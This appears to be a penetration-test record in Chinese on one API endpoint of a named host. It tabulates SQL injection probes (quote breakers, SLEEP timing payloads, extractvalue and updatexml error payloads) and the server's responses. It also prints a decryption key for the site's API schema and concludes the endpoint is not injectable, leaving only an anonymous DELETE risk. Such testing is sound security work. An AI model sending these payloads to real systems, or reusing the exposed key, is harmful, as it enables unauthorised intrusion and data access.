## 矩阵（串行，间隔 1s，max-time 10s，Host: officialadmin.adcs02.top，直连 18.138.108.53）
| payload | HTTP | size | time | body |
|---|---|---|---|---|
| 999999 | 200 | 43 | 0.547s | {"code":0,"msg":"操作成功"} |
| abc | 200 | 62 | 0.545s | 系统繁忙 |
| 999999' | 200 | 62 | 0.549s | 系统繁忙 |
| 999999" | 200 | 62 | 0.550s | 系统繁忙 |
| 999999) | 200 | 62 | 0.592s | 系统繁忙 |
| 999999 AND 1=2 | 200 | 62 | 0.567s | 系统繁忙 |
| 999999 AND SLEEP(5) | 200 | 62 | 0.554s | 系统繁忙 |
| 999999 AND (SELECT 1 FROM (SELECT SLEEP(5))x) | 200 | 62 | 0.549s | 系统繁忙 |
| 999999 AND IF(1=1,SLEEP(5),0) | 200 | 62 | 0.568s | 系统繁忙 |
| 999999 AND extractvalue(1,concat(0x7e,database())) | 200 | 62 | 0.548s | 系统繁忙 |
| 999999 AND updatexml(1,concat(0x7e,version()),1) | 200 | 62 | 0.580s | 系统繁忙 |
| status[]=1 | 400 | 435 | 0.570s | Tomcat Bad Request |

## Schema 证据
GET /api/advertise/v3/api-docs → 200/13722B AES-GCM 信封；key=d406afdecabaa51bf1fe059e7f9bfdd1bc5290fe9cef69932d16fefeeb1dbb2a，base64(nonce12||ct||tag)。
解密后 16 路径，deleteByStatus: parameters=[{name:status,in:query,required:true,schema:{type:integer,format:int32}}]，summary「通过状态，删除图片下载表数据」，返回 ResultVoid。

## 结论
非整数在 Spring @RequestParam Integer 绑定阶段抛类型转换异常 → 全局异常处理器 → 62B 系统繁忙；未进入 Controller/Service/MyBatis，SLEEP 不可能执行（实测无延迟）。该端点注入面封线。仅存在的真实风险是匿名 DELETE 写语义本身（见条目 ad-advertise-server-sync-deletebystatus-anon-delete）。